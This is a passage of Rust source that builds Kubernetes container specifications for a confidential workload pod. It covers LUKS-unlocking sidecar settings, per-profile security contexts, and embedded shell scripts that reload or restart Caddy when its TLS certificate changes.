//! Container builders for the confidential workload pod.
//!
//! Phase 5 introduces a fourth container `enclava-init` (Rust replacement for
//! bootstrap_script.sh) and reshapes app/caddy to drop privileged + shell
//! interpolation. App/caddy processes start under an argv-preserving
//! `enclava-wait-exec` helper copied from the trusted enclava-init image, then
//! `enclava-init` opens LUKS and stays alive as the in-guest bind-mount source.
//! The legacy bootstrap_script.sh path is still emittable behind the
//! `LEGACY_BOOTSTRAP_SCRIPT=true` env var so existing pods can be reconciled
//! without disruption; new deploys default to the enclava-init shape.

use k8s_openapi::api::core::v1::{
    Capabilities, Container, ContainerPort, EnvVar, ExecAction, Probe, SecurityContext,
    VolumeDevice, VolumeMount,
};
use k8s_openapi::apimachinery::pkg::api::resource::Quantity;

use crate::manifest::cc_init_data;
use crate::manifest::volumes::{VolumeLayout, reload_pickup_signed, volume_layout};
use crate::types::{CaddyTlsMode, ConfidentialApp, WorkloadSecurityProfile};
use enclava_common::types::UnlockMode;

/// True when the operator has opted back into the legacy bootstrap_script.sh
/// flow. Defaults to false — Phase 5 ships enclava-init as the default.
pub fn legacy_bootstrap_enabled() -> bool {
    std::env::var("LEGACY_BOOTSTRAP_SCRIPT")
        .map(|v| v.eq_ignore_ascii_case("true") || v == "1")
        .unwrap_or(false)
}

/// Image reference for the enclava-init initContainer. Production release
/// builds require a digest-pinned operator-supplied image; debug builds keep a
/// placeholder so manifest unit tests do not need registry access.
pub fn enclava_init_image() -> String {
    let image = std::env::var("ENCLAVA_INIT_IMAGE").unwrap_or_else(|_| {
        if cfg!(debug_assertions) {
            "enclava-init:dev".to_string()
        } else {
            panic!("ENCLAVA_INIT_IMAGE must be set to a digest-pinned image")
        }
    });
    if !cfg!(debug_assertions) && !image.contains("@sha256:") {
        panic!("ENCLAVA_INIT_IMAGE must be digest-pinned with @sha256:")
    }
    image
}

pub const ENCLAVA_WAIT_EXEC_PATH: &str = "/enclava-tools/enclava-wait-exec";
pub const APP_SEED_PATH: &str = "/state/app/seed";
pub const CADDY_SEED_PATH: &str = "/state/caddy/seed";
pub const CADDY_ACME_TLS_PORT: i32 = enclava_common::types::TENANT_INGRESS_TLS_PORT as i32;
pub const CADDY_INTERNAL_TLS_PORT: i32 = 10443;
pub const CADDY_INTERNAL_RUNTIME_PATH: &str = "/run/enclava/caddy-runtime";
pub const UNLOCK_SOCKET_PATH: &str = "/run/enclava-unlock/unlock.sock";
pub const ENCLAVA_LOG_SPOOL_DIR: &str = "/run/enclava-logs";

/// Key-namespaced workload log spool path `<container>-<recipient_digest>.jsonl`
/// (cap#290 round-2 review): distinct log-encryption recipients spool to
/// distinct files so a key rotation cannot interleave frames encrypted to
/// different recipients, and the guest-side generation cleanup can retire
/// the previous generation. The digest is the canonical `sha256:`-prefixed
/// base64url from `validate_public_key` with the scheme prefix stripped.
fn log_spool_path(container: &str, public_key_sha256: &str) -> String {
    let digest = public_key_sha256
        .strip_prefix("sha256:")
        .unwrap_or(public_key_sha256);
    format!("{ENCLAVA_LOG_SPOOL_DIR}/{container}-{digest}.jsonl")
}

pub const ENCLAVA_LOG_RELAY_PORT: i32 = 8082;
/// Start of both broker-TLS wrapper scripts: wait for the certificate handoff.
macro_rules! broker_tls_handoff_wait {
    () => {
        concat!(
            "trap 'exit 0' TERM INT\n",
            "i=0\n",
            "while [ \"$i\" -lt 300 ]; do\n",
            "  if [ -r '/run/enclava/caddy-runtime/certificates/tls.crt' ] && [ -r '/run/enclava/caddy-runtime/certificates/tls.key' ]; then break; fi\n",
            "  if [ \"$i\" = 0 ] || [ $((i % 10)) -eq 0 ]; then echo 'tenant-ingress waiting for TLS certificate handoff' >&2; fi\n",
            "  i=$((i + 1))\n",
            "  sleep 1\n",
            "done\n",
            "if [ ! -r '/run/enclava/caddy-runtime/certificates/tls.crt' ] || [ ! -r '/run/enclava/caddy-runtime/certificates/tls.key' ]; then echo 'tenant-ingress TLS certificate handoff missing or unreadable' >&2; exit 1; fi\n",
        )
    };
}

const CADDY_DNS01_BROKER_TLS_HANDOFF_SCRIPT: &str = concat!(
    broker_tls_handoff_wait!(),
    "certstamp() { cksum '/run/enclava/caddy-runtime/certificates/tls.crt' 2>/dev/null || wc -c '/run/enclava/caddy-runtime/certificates/tls.crt' 2>/dev/null || echo none; }\n",
    "# The generated Caddyfile has `admin off`, so there is no reload API:\n",
    "# renewed certificates are picked up by restarting caddy when the\n",
    "# tls.crt checksum changes (checked once a minute, atomic handoff\n",
    "# writes keep the watched file complete).\n",
    "while true; do\n",
    "  rc=0\n",
    "  if /usr/bin/caddy validate --config /etc/caddy/Caddyfile; then\n",
    "    stamp=$(certstamp)\n",
    "    /usr/bin/caddy run --config /etc/caddy/Caddyfile &\n",
    "    caddy_pid=$!\n",
    "    ticks=0\n",
    "    while kill -0 \"$caddy_pid\" 2>/dev/null; do\n",
    "      ticks=$((ticks + 1))\n",
    "      if [ $((ticks % 60)) -eq 0 ] && [ \"$(certstamp)\" != \"$stamp\" ]; then\n",
    "        echo 'tenant-ingress TLS certificate changed; restarting caddy' >&2\n",
    "        kill \"$caddy_pid\" 2>/dev/null || true\n",
    "        n=0\n",
    "        while kill -0 \"$caddy_pid\" 2>/dev/null && [ \"$n\" -lt 30 ]; do n=$((n + 1)); sleep 1; done\n",
    "        kill -9 \"$caddy_pid\" 2>/dev/null || true\n",
    "        break\n",
    "      fi\n",
    "      sleep 1\n",
    "    done\n",
    "    wait \"$caddy_pid\" || rc=$?\n",
    "  else\n",
    "    rc=$?\n",
    "  fi\n",
    "  echo \"tenant-ingress caddy exited rc=$rc; restarting in 5s\" >&2\n",
    "  sleep 5\n",
    "done"
);
/// Like [`CADDY_DNS01_BROKER_TLS_HANDOFF_SCRIPT`], but a renewed certificate is
/// loaded by a config reload, so the listener stays up. Selected by the signed
/// agent policy ([`reload_pickup_signed`]), which also pins these bytes; the
/// policy signing service carries the same text. It is used only for the
/// restricted profile ([`broker_tls_script`]).
///
/// Caddy runs from a copy of the Caddyfile that has the admin API on a Unix
/// socket in this container's own /tmp (not on a shared volume). If that copy
/// cannot be produced, the last checked one is kept. Without one, or if Caddy
/// does not start with the socket three times, the script picks certificates up
/// by restart, running an in-memory snapshot of the Caddyfile whose adapted
/// config has the admin endpoint disabled. Without that it does not start Caddy.
///
/// A renewal counts as done only when the listener serves the new leaf. A
/// rejected replacement leaves Caddy running. A valid one that is still not
/// served after three reloads, or while the served leaf expires within a day,
/// is picked up by restart.
const CADDY_DNS01_BROKER_TLS_RELOAD_SCRIPT: &str = concat!(
    broker_tls_handoff_wait!(),
    "src=/etc/caddy/Caddyfile\n",
    "run=/tmp/enclava-caddy\n",
    "admin=\"unix/$run/admin.sock\"\n",
    "certstamp() { cat '/run/enclava/caddy-runtime/certificates/tls.crt' 2>/dev/null || echo none; }\n",
    "first_pem() { awk '/BEGIN CERTIFICATE/{f=1;next} /END CERTIFICATE/{if(f)exit} f{printf \"%s\",$1}'; }\n",
    "file_leaf() { first_pem < '/run/enclava/caddy-runtime/certificates/tls.crt'; }\n",
    "# The leaf the listener serves for the first site. The requested path is\n",
    "# answered by the attestation proxy, not by the app.\n",
    "served_certs() {\n",
    "  site=$(sed -n 's/^\\([a-z0-9.-]*:[0-9]*\\)[, ].*{$/\\1/p' \"$cfg\" | sed -n 1p)\n",
    "  curl -ks --noproxy '*' --head --max-time 10 --connect-to \"$site:127.0.0.1:${site##*:}\" -o /dev/null -w '%{certs}' \"https://$site/.well-known/confidential/tls-check\" 2>/dev/null\n",
    "}\n",
    "# One failed handshake proves nothing; try up to three times.\n",
    "probe() {\n",
    "  for i in 1 2 3; do\n",
    "    certs=$(served_certs) || true\n",
    "    served=$(printf '%s\\n' \"$certs\" | first_pem)\n",
    "    if [ -n \"$served\" ]; then return 0; fi\n",
    "    if [ \"$i\" != 3 ]; then sleep 2; fi\n",
    "  done\n",
    "}\n",
    "# True when the served leaf expires within a day.\n",
    "expiring() {\n",
    "  end=$(printf '%s\\n' \"$certs\" | sed -n 's/^Expire date:\\(.*\\)$/\\1/p' | sed -n 1p)\n",
    "  [ -n \"$end\" ] || return 1\n",
    "  at=$(date -u -D '%b %d %H:%M:%S %Y GMT' -d \"$end\" +%s 2>/dev/null) || return 1\n",
    "  [ $((at - $(date +%s))) -lt 86400 ]\n",
    "}\n",
    "# Text is checked and run from memory, so both see the same bytes.\n",
    "admin_disabled() { printf '%s\\n' \"$1\" | /usr/bin/caddy adapt --config /dev/stdin --adapter caddyfile 2>/dev/null | grep -qF '\"admin\":{\"disabled\":true'; }\n",
    "valid_text() { printf '%s\\n' \"$1\" | /usr/bin/caddy validate --config /dev/stdin --adapter caddyfile >/dev/null 2>&1; }\n",
    "# Replaces the running copy only with one that passed both checks.\n",
    "prepare() {\n",
    "  if ! mkdir -p -m 700 \"$run\"; then echo 'tenant-ingress cannot create its runtime directory' >&2; return 1; fi\n",
    "  if [ \"$(grep -cx '  admin off' \"$src\")\" != 1 ]; then echo \"tenant-ingress expected one 'admin off' line in the Caddyfile\" >&2; return 1; fi\n",
    "  sed -e \"s|^  admin off\\$|  admin $admin|\" \\\n",
    "    -e 's|^\\( *\\)\\(reverse_proxy .*\\)$|\\1\\2 {\\n\\1  stream_close_delay 24h\\n\\1}|' \\\n",
    "    \"$src\" > \"$run/Caddyfile.next\" || return 1\n",
    "  if ! /usr/bin/caddy adapt --config \"$run/Caddyfile.next\" --adapter caddyfile 2>/dev/null | grep -qF \"\\\"admin\\\":{\\\"listen\\\":\\\"$admin\\\",\\\"config\\\":{\\\"persist\\\":false}}\"; then echo 'tenant-ingress admin endpoint is not the expected Unix socket' >&2; return 1; fi\n",
    "  mv \"$run/Caddyfile.next\" \"$run/Caddyfile\"\n",
    "}\n",
    "valid() { /usr/bin/caddy validate --config \"$1\" --adapter caddyfile >/dev/null 2>&1; }\n",
    "# 0: the new certificate is served. 1: keep caddy, retry later. 2: restart.\n",
    "pickup() {\n",
    "  if [ \"$mode\" = reload ] && [ \"$(cat \"$src\")\" != \"$source\" ]; then\n",
    "    source=$(cat \"$src\")\n",
    "    prepare || echo 'tenant-ingress keeping the last checked Caddyfile copy' >&2\n",
    "  fi\n",
    "  if [ \"$mode\" = restart ]; then\n",
    "    text=$(cat \"$src\")\n",
    "    if admin_disabled \"$text\" && valid_text \"$text\"; then return 2; fi\n",
    "    echo 'tenant-ingress new TLS certificate or config rejected; keeping the running caddy' >&2\n",
    "    return 1\n",
    "  fi\n",
    "  if ! valid \"$cfg\"; then echo 'tenant-ingress new TLS certificate or config rejected; keeping the running caddy' >&2; return 1; fi\n",
    "  timeout -s KILL 60 /usr/bin/caddy reload --force --config \"$cfg\" --adapter caddyfile --address \"$admin\" >/dev/null 2>&1 || true\n",
    "  leaf=$(file_leaf)\n",
    "  probe\n",
    "  if [ -n \"$leaf\" ] && [ \"$served\" = \"$leaf\" ]; then echo 'tenant-ingress serving the new TLS certificate' >&2; return 0; fi\n",
    "  if [ -z \"$served\" ]; then echo 'tenant-ingress caddy is not serving after reload; restarting' >&2; return 2; fi\n",
    "  failures=$((failures + 1))\n",
    "  if [ \"$failures\" -ge 3 ] || expiring; then echo 'tenant-ingress new TLS certificate not served after reload; restarting caddy' >&2; return 2; fi\n",
    "  echo 'tenant-ingress new TLS certificate not served after reload; keeping the running caddy' >&2\n",
    "  return 1\n",
    "}\n",
    "# Consecutive starts with the admin socket that did not stay up.\n",
    "failed_starts=0\n",
    "while true; do\n",
    "  rc=0\n",
    "  ticks=0\n",
    "  source=$(cat \"$src\")\n",
    "  mode=reload\n",
    "  cfg=$run/Caddyfile\n",
    "  if [ \"$failed_starts\" -ge 3 ] && admin_disabled \"$source\"; then\n",
    "    mode=restart\n",
    "  elif ! prepare; then\n",
    "    if [ -e \"$cfg\" ]; then\n",
    "      echo 'tenant-ingress keeping the last checked Caddyfile copy' >&2\n",
    "    elif admin_disabled \"$source\"; then\n",
    "      mode=restart\n",
    "    else\n",
    "      echo 'tenant-ingress not starting caddy: the Caddyfile does not disable the admin endpoint' >&2\n",
    "      mode=none\n",
    "    fi\n",
    "  fi\n",
    "  if [ \"$mode\" = restart ]; then\n",
    "    echo 'tenant-ingress picking up TLS certificates by restart only' >&2\n",
    "    cfg=/dev/stdin\n",
    "  fi\n",
    "  if [ \"$mode\" != none ] && printf '%s\\n' \"$source\" | /usr/bin/caddy validate --config \"$cfg\" --adapter caddyfile; then\n",
    "    stamp=$(certstamp)\n",
    "    rm -f \"$run/admin.sock\" || true\n",
    "    printf '%s\\n' \"$source\" | /usr/bin/caddy run --config \"$cfg\" --adapter caddyfile &\n",
    "    caddy_pid=$!\n",
    "    due=60\n",
    "    backoff=60\n",
    "    failures=0\n",
    "    while kill -0 \"$caddy_pid\" 2>/dev/null; do\n",
    "      ticks=$((ticks + 1))\n",
    "      if [ \"$ticks\" -ge \"$due\" ]; then\n",
    "        due=$((ticks + 60))\n",
    "        next=$(certstamp)\n",
    "        if [ \"$next\" != \"$stamp\" ]; then\n",
    "          result=0\n",
    "          pickup || result=$?\n",
    "          if [ \"$result\" = 0 ]; then\n",
    "            stamp=$next\n",
    "            backoff=60\n",
    "            failures=0\n",
    "          elif [ \"$result\" = 1 ]; then\n",
    "            due=$((ticks + backoff))\n",
    "            backoff=$((backoff * 2))\n",
    "            if [ \"$backoff\" -gt 960 ]; then backoff=960; fi\n",
    "          else\n",
    "            kill \"$caddy_pid\" 2>/dev/null || true\n",
    "            n=0\n",
    "            while kill -0 \"$caddy_pid\" 2>/dev/null && [ \"$n\" -lt 30 ]; do n=$((n + 1)); sleep 1; done\n",
    "            kill -9 \"$caddy_pid\" 2>/dev/null || true\n",
    "            break\n",
    "          fi\n",
    "        fi\n",
    "      fi\n",
    "      sleep 1\n",
    "    done\n",
    "    wait \"$caddy_pid\" || rc=$?\n",
    "  else\n",
    "    rc=$?\n",
    "  fi\n",
    "  if [ \"$mode\" = reload ]; then\n",
    "    if [ \"$ticks\" -lt 10 ]; then failed_starts=$((failed_starts + 1)); else failed_starts=0; fi\n",
    "  fi\n",
    "  echo \"tenant-ingress caddy exited rc=$rc; restarting in 5s\" >&2\n",
    "  sleep 5\n",
    "done"
);

/// Whether a deployment with this TLS mode and primary profile renders the
/// reload script when its signed policy selects it: broker TLS, the restricted
/// profile, not the legacy bootstrap. The signing service makes the same choice
/// from the signed security context; the two must agree or the guest refuses
/// the container.
pub fn renders_reload_when_signed(
    tls_mode: CaddyTlsMode,
    primary_profile: WorkloadSecurityProfile,
) -> bool {
    let restricted = match primary_profile {
        WorkloadSecurityProfile::Restricted => true,
        WorkloadSecurityProfile::PlatformManagedSshRelay | WorkloadSecurityProfile::RootfulSudo => {
            false
        }
    };
    restricted && tls_mode == CaddyTlsMode::Dns01Broker && !legacy_bootstrap_enabled()
}

fn app_renders_reload_when_signed(app: &ConfidentialApp) -> bool {
    app.primary_container().is_some_and(|primary| {
        renders_reload_when_signed(
            app.attestation.caddy_tls_mode,
            primary.workload_security_profile,
        )
    })
}

/// Whether the signed policy selects a reload script this deployment would not
/// render. Such a deployment could not start.
pub fn reload_selection_is_not_rendered(app: &ConfidentialApp) -> bool {
    reload_pickup_signed(app) && !app_renders_reload_when_signed(app)
}

fn broker_tls_script(app: &ConfidentialApp) -> &'static str {
    if app_renders_reload_when_signed(app) && reload_pickup_signed(app) {
        CADDY_DNS01_BROKER_TLS_RELOAD_SCRIPT
    } else {
        CADDY_DNS01_BROKER_TLS_HANDOFF_SCRIPT
    }
}

const CAP_CONFIG_READY_MARKER: &str = "/state/.enclava/luks-ready";
const CAP_CONFIG_FILE_GID: &str = "10001";
const PLATFORM_MANAGED_SSH_RELAY_CAPS: &[&str] =
    &["CHOWN", "DAC_OVERRIDE", "FOWNER", "SETGID", "SETUID"];
const ROOTFUL_SUDO_CAPS: &[&str] = &[
    "CHOWN",
    "DAC_OVERRIDE",
    "FOWNER",
    "SETGID",
    "SETUID",
    "AUDIT_WRITE",
];

fn app_startup_probe(app: &ConfidentialApp, app_port: u16) -> Option<Probe> {
    if app.unlock_mode == UnlockMode::Password {
        return None;
    }
    Some(Probe {
        tcp_socket: Some(k8s_openapi::api::core::v1::TCPSocketAction {
            port: k8s_openapi::apimachinery::pkg::util::intstr::IntOrString::Int(app_port as i32),
            ..Default::default()
        }),
        period_seconds: Some(10),
        failure_threshold: Some(180),
        ..Default::default()
    })
}

fn workload_profile_runs_as_root(profile: WorkloadSecurityProfile) -> bool {
    matches!(
        profile,
        WorkloadSecurityProfile::PlatformManagedSshRelay | WorkloadSecurityProfile::RootfulSudo
    )
}

fn shell_escape_arg(arg: &str) -> String {
    if arg.is_empty() {
        return "''".to_string();
    }
    let escaped = arg.replace('\'', "'\"'\"'");
    format!("'{escaped}'")
}

fn shell_escape_argv(args: &[String]) -> String {
    args.iter()
        .map(|arg| shell_escape_arg(arg))
        .collect::<Vec<_>>()
        .join(" ")
}

fn ownership_mode_str(mode: UnlockMode) -> &'static str {
    match mode {
        UnlockMode::Auto => "auto-unlock",
        UnlockMode::Password => "password",
    }
}

fn required_config_keys_from_primary(app: &ConfidentialApp) -> Option<String> {
    let primary = app.primary_container()?;
    if let Some(value) = primary.env.get("ENCLAVA_REQUIRED_CONFIG_KEYS")
        && let Some(keys) = normalize_required_config_keys(value)
    {
        return Some(keys);
    }
    primary
        .command
        .as_ref()?
        .iter()
        .find_map(|arg| required_config_keys_from_arg(arg))
}

fn required_config_keys_from_arg(arg: &str) -> Option<String> {
    const PREFIX: &str = "ENCLAVA_REQUIRED_CONFIG_KEYS=";
    let value = arg.split_once(PREFIX)?.1;
    let value = value
        .split(|ch: char| ch.is_ascii_whitespace() || ch == ';')
        .next()
        .unwrap_or_default()
        .trim_matches('"')
        .trim_matches('\'');
    normalize_required_config_keys(value)
}

fn normalize_required_config_keys(value: &str) -> Option<String> {
    let keys = value
        .split(',')
        .map(str::trim)
        .filter(|key| !key.is_empty())
        .collect::<Vec<_>>();
    if keys.is_empty() || keys.iter().any(|key| !is_valid_config_key(key)) {
        return None;
    }
    Some(keys.join(","))
}

fn is_valid_config_key(key: &str) -> bool {
    let mut chars = key.chars();
    match chars.next() {
        Some(ch) if ch.is_ascii_alphabetic() || ch == '_' => {}
        _ => return false,
    }
    chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

fn env(name: &str, value: &str) -> EnvVar {
    EnvVar {
        name: name.to_string(),
        value: Some(value.to_string()),
        ..Default::default()
    }
}

fn env_field_ref(name: &str, field_path: &str) -> EnvVar {
    use k8s_openapi::api::core::v1::{EnvVarSource, ObjectFieldSelector};
    EnvVar {
        name: name.to_string(),
        value_from: Some(EnvVarSource {
            field_ref: Some(ObjectFieldSelector {
                field_path: field_path.to_string(),
                ..Default::default()
            }),
            ..Default::default()
        }),
        ..Default::default()
    }
}

/// Build the app container.
///
/// Phase 5 default: unprivileged, drops ALL caps, reads its seed from
/// `/state/app/seed` written by the enclava-init sidecar. The user's
/// command is passed as a proper argv list — no `sh -c` interpolation.
pub fn build_app_container(app: &ConfidentialApp) -> Container {
    let primary = app
        .primary_container()
        .expect("app must have a primary container");

    let app_port = primary.port.unwrap_or(8080);
    let legacy = legacy_bootstrap_enabled();

    let mut env_vars = Vec::new();
    if legacy {
        let mode = ownership_mode_str(app.unlock_mode);
        let bind_mounts_str = primary
            .storage_paths
            .iter()
            .map(|path| {
                let subdir = path.trim_start_matches('/').replace('/', "-");
                format!("{}/{}:{}", app.storage.app_data.mount_path, subdir, path)
            })
            .collect::<Vec<_>>()
            .join(",");
        env_vars.extend([
            env("CRYPTSETUP_DEVICE", &app.storage.app_data.device_path),
            env("VOLUME_MOUNT_POINT", &app.storage.app_data.mount_path),
            env("SECURE_PV_STRIP_RUNTIME_CAPS", "true"),
            env("SECURE_PV_LUKS_INTEGRITY", "hmac-sha256"),
            env("SECURE_PV_BIND_MOUNTS", &bind_mounts_str),
            env("SECURE_PV_EXEC_AS", "10001:10001"),
            env("SECURE_PV_CHOWN_RECURSIVE", "true"),
            env("WORKLOAD_SECRET_SOURCE", "kbs"),
            env(
                "WORKLOAD_SECRET_PATH",
                "/run/secure-pv/workload-secret-seed",
            ),
            env("KBS_CDH_ENDPOINT", "http://127.0.0.1:8081/cdh/resource"),
            env_field_ref("LUKS_MAPPING_NAME", "metadata.name"),
            env("ENCLAVA_SECURE_PV_BOOTSTRAP", "1"),
            env("SECURE_PV_RESET_ON_KEY_MISMATCH", "false"),
            env("STORAGE_OWNERSHIP_MODE", mode),
            env("OWNERSHIP_SLOT", "app-data"),
            env("OWNERSHIP_MOUNT_PATH", "/run/ownership-signal"),
            env("SKIP_ATTESTATION_CHECK", "true"),
            env("KBS_FETCH_RETRIES", "120"),
            env("KBS_FETCH_RETRY_SLEEP_SECONDS", "2"),
            env("KBS_FETCH_MAX_SLEEP_SECONDS", "10"),
            env("KBS_FETCH_REQUEST_TIMEOUT_SECONDS", "8"),
        ]);
    } else {
        env_vars.push(env("APP_SEED_PATH", APP_SEED_PATH));
        env_vars.push(env("VOLUME_MOUNT_POINT", "/state"));
        env_vars.push(env("ENCLAVA_CONTAINER_NAME", &primary.name));
        env_vars.push(env("ENCLAVA_STARTED_DIR", "/run/enclava/containers"));
        env_vars.push(env("ENCLAVA_INIT_READY_FILE", "/run/enclava/init-ready"));
        if let Some(log_encryption) = app.log_encryption.as_ref() {
            env_vars.push(env("ENCLAVA_LOG_ENCRYPTION_KEY_ID", &log_encryption.key_id));
            env_vars.push(env("ENCLAVA_LOG_ORG_ID", &app.tenant_id));
            env_vars.push(env("ENCLAVA_LOG_APP_NAME", &app.name));
            env_vars.push(env(
                "ENCLAVA_LOG_DEPLOYMENT_ID",
                &app.deployment_id.to_string(),
            ));
            env_vars.push(env(
                "ENCLAVA_LOG_ENCRYPTION_PUBLIC_KEY_BASE64URL",
                &log_encryption.public_key_base64url,
            ));
            env_vars.push(env(
                "ENCLAVA_LOG_ENCRYPTION_PUBLIC_KEY_SHA256",
                &log_encryption.public_key_sha256,
            ));
            env_vars.push(env("ENCLAVA_LOG_CONTAINER_NAME", &primary.name));
            env_vars.push(env(
                "ENCLAVA_LOG_SPOOL_PATH",
                &log_spool_path(&primary.name, &log_encryption.public_key_sha256),
            ));
        }
    }

    let (command, args): (Option<Vec<String>>, Option<Vec<String>>) = if legacy {
        let user_cmd = if let Some(ref cmd) = primary.command {
            shell_escape_argv(cmd)
        } else {
            "/bin/sh -c 'exec /usr/local/bin/app'".to_string()
        };
        (
            Some(vec![
                "/bin/sh".to_string(),
                "-c".to_string(),
                format!("/secure-pv/bootstrap.sh -- {user_cmd}"),
            ]),
            None,
        )
    } else {
        (
            Some(vec![ENCLAVA_WAIT_EXEC_PATH.to_string()]),
            primary.command.clone(),
        )
    };

    let mut volume_mounts = Vec::new();
    if legacy {
        volume_mounts.extend([
            VolumeMount {
                name: "secure-pv-bootstrap".to_string(),
                mount_path: "/secure-pv".to_string(),
                read_only: Some(true),
                ..Default::default()
            },
            VolumeMount {
                name: "startup".to_string(),
                mount_path: "/startup".to_string(),
                read_only: Some(true),
                ..Default::default()
            },
            VolumeMount {
                name: "ownership-signal".to_string(),
                mount_path: "/run/ownership-signal".to_string(),
                ..Default::default()
            },
        ]);
    } else {
        volume_mounts.push(VolumeMount {
            name: "enclava-tools".to_string(),
            mount_path: "/enclava-tools".to_string(),
            read_only: Some(true),
            ..Default::default()
        });
        if primary.command.is_none() {
            volume_mounts.push(VolumeMount {
                name: "startup".to_string(),
                mount_path: "/startup".to_string(),
                read_only: Some(true),
                ..Default::default()
            });
        }
        volume_mounts.push(VolumeMount {
            name: "unlock-socket".to_string(),
            mount_path: "/run/enclava".to_string(),
            ..Default::default()
        });
        volume_mounts.push(VolumeMount {
            name: "state-mount".to_string(),
            mount_path: "/state".to_string(),
            mount_propagation: Some("HostToContainer".to_string()),
            ..Default::default()
        });
        if app.log_encryption.is_some() {
            // Under the v2 layout enclava-init re-binds this mountpoint
            // onto the encrypted state PVC after unlock; HostToContainer
            // lets the workload see that re-bind (cap#289).
            let propagation = (volume_layout(app) == VolumeLayout::GuestMemoryV2)
                .then(|| "HostToContainer".to_string());
            volume_mounts.push(VolumeMount {
                name: "logs".to_string(),
                mount_path: ENCLAVA_LOG_SPOOL_DIR.to_string(),
                read_only: Some(false),
                mount_propagation: propagation,
                ..Default::default()
            });
        }
    }

    let security_context = if legacy {
        SecurityContext {
            privileged: Some(true),
            allow_privilege_escalation: Some(true),
            run_as_user: Some(0),
            run_as_group: Some(0),
            run_as_non_root: Some(false),
            capabilities: Some(Capabilities {
                drop: Some(vec!["ALL".to_string()]),
                add: Some(vec!["SYS_ADMIN".to_string()]),
            }),
            ..Default::default()
        }
    } else if workload_profile_runs_as_root(primary.workload_security_profile) {
        let (allow_privilege_escalation, read_only_root_filesystem) =
            match primary.workload_security_profile {
                WorkloadSecurityProfile::RootfulSudo => (true, false),
                WorkloadSecurityProfile::PlatformManagedSshRelay => (false, true),
                WorkloadSecurityProfile::Restricted => unreachable!("handled by else branch"),
            };
        SecurityContext {
            privileged: Some(false),
            allow_privilege_escalation: Some(allow_privilege_escalation),
            run_as_user: Some(0),
            run_as_group: Some(0),
            run_as_non_root: Some(false),
            read_only_root_filesystem: Some(read_only_root_filesystem),
            capabilities: Some(Capabilities {
                drop: Some(vec!["ALL".to_string()]),
                add: Some(
                    match primary.workload_security_profile {
                        WorkloadSecurityProfile::PlatformManagedSshRelay => {
                            PLATFORM_MANAGED_SSH_RELAY_CAPS
                        }
                        WorkloadSecurityProfile::RootfulSudo => ROOTFUL_SUDO_CAPS,
                        WorkloadSecurityProfile::Restricted => {
                            unreachable!("handled by else branch")
                        }
                    }
                    .iter()
                    .map(|cap| (*cap).to_string())
                    .collect(),
                ),
            }),
            ..Default::default()
        }
    } else {
        SecurityContext {
            privileged: Some(false),
            allow_privilege_escalation: Some(false),
            run_as_user: Some(10001),
            run_as_group: Some(10001),
            run_as_non_root: Some(true),
            read_only_root_filesystem: Some(true),
            capabilities: Some(Capabilities {
                drop: Some(vec!["ALL".to_string()]),
                add: None,
            }),
            ..Default::default()
        }
    };

    let volume_devices = if legacy {
        Some(vec![VolumeDevice {
            name: "state".to_string(),
            device_path: "/dev/csi0".to_string(),
        }])
    } else {
        None
    };

    Container {
        name: primary.name.clone(),
        image: Some(primary.image.digest_ref()),
        command,
        args,
        env: Some(env_vars),
        ports: Some(vec![ContainerPort {
            container_port: app_port as i32,
            ..Default::default()
        }]),
        volume_devices,
        volume_mounts: Some(volume_mounts),
        security_context: Some(security_context),
        resources: Some(k8s_openapi::api::core::v1::ResourceRequirements {
            requests: Some({
                let mut m = std::collections::BTreeMap::new();
                m.insert(
                    "memory".to_string(),
                    Quantity(app.render_inputs().app_memory_request),
                );
                m.insert(
                    "cpu".to_string(),
                    Quantity(crate::manifest::shape::app_cpu_request(&app.resources.cpu)),
                );
                m
            }),
            limits: Some({
                let mut m = std::collections::BTreeMap::new();
                m.insert("memory".to_string(), Quantity(app.resources.memory.clone()));
                m.insert("cpu".to_string(), Quantity(app.resources.cpu.clone()));
                m
            }),
            ..Default::default()
        }),
        liveness_probe: None,
        startup_probe: app_startup_probe(app, app_port),
        readiness_probe: Some(k8s_openapi::api::core::v1::Probe {
            tcp_socket: Some(k8s_openapi::api::core::v1::TCPSocketAction {
                port: k8s_openapi::apimachinery::pkg::util::intstr::IntOrString::Int(
                    app_port as i32,
                ),
                ..Default::default()
            }),
            initial_delay_seconds: Some(0),
            period_seconds: Some(10),
            ..Default::default()
        }),
        ..Default::default()
    }
}

/// Name of the enclava-init sidecar container. The rollout watcher keys its
/// transient-restart tolerance on it; the value is part of the rendered
/// (signed) manifest and must not change.
pub const ENCLAVA_INIT_CONTAINER_NAME: &str = "enclava-init";

/// Build the enclava-init mounter sidecar (Phase 5).
///
/// Performs Argon2id-based unlock or KBS autounlock, opens both LUKS block
/// PVCs, mounts the decrypted filesystems into shared mountpoint volumes, runs
/// the Trustee policy verification chain, writes per-component HKDF seeds to
/// /state/{caddy,app}/seed, bind-mounts the decrypted paths into app/caddy
/// mount namespaces, marks itself ready, and then stays alive. Live Kata
/// SEV-SNP validation showed the worker runtime must combine block hotplug with
/// `virtio-9p` filesystem sharing. CAP avoids Kubernetes mountPropagation, so
/// app/caddy start under an in-image `enclava-wait-exec` helper and signal this
/// sidecar with their PIDs before it opens the devices.
///
/// The sidecar needs device-mapper and mount namespace rights. App and caddy
/// remain unprivileged and only consume the decrypted mountpoints.
pub fn build_enclava_init_container(app: &ConfidentialApp) -> Container {
    let init_memory = app.render_inputs().init_memory;
    let primary = app.primary_container().unwrap();
    let wait_containers = format!("{},tenant-ingress,attestation-proxy", primary.name);
    let mut env_vars = vec![
        env("ENCLAVA_INIT_CONFIG", "/etc/enclava-init/config.toml"),
        env("ENCLAVA_INIT_STAY_ALIVE", "true"),
        env("ENCLAVA_INIT_READY_FILE", "/run/enclava/init-ready"),
        env("ENCLAVA_INIT_STARTED_DIR", "/run/enclava/containers"),
        env("ENCLAVA_INIT_UNLOCK_SOCKET_GID", "10001"),
        env("ENCLAVA_INIT_WAIT_FOR_CONTAINERS", &wait_containers),
        env("KBS_FETCH_RETRIES", "120"),
        env("KBS_FETCH_RETRY_SLEEP_SECONDS", "2"),
        env("KBS_FETCH_REQUEST_TIMEOUT_SECONDS", "10"),
    ];
    if let Some(log_encryption) = app.log_encryption.as_ref() {
        env_vars.push(env(
            "ENCLAVA_LOG_RELAY_BIND",
            &format!("127.0.0.1:{ENCLAVA_LOG_RELAY_PORT}"),
        ));
        env_vars.push(env("ENCLAVA_LOG_RELAY_CONTAINER", &primary.name));
        env_vars.push(env(
            "ENCLAVA_LOG_RELAY_SPOOL_PATH",
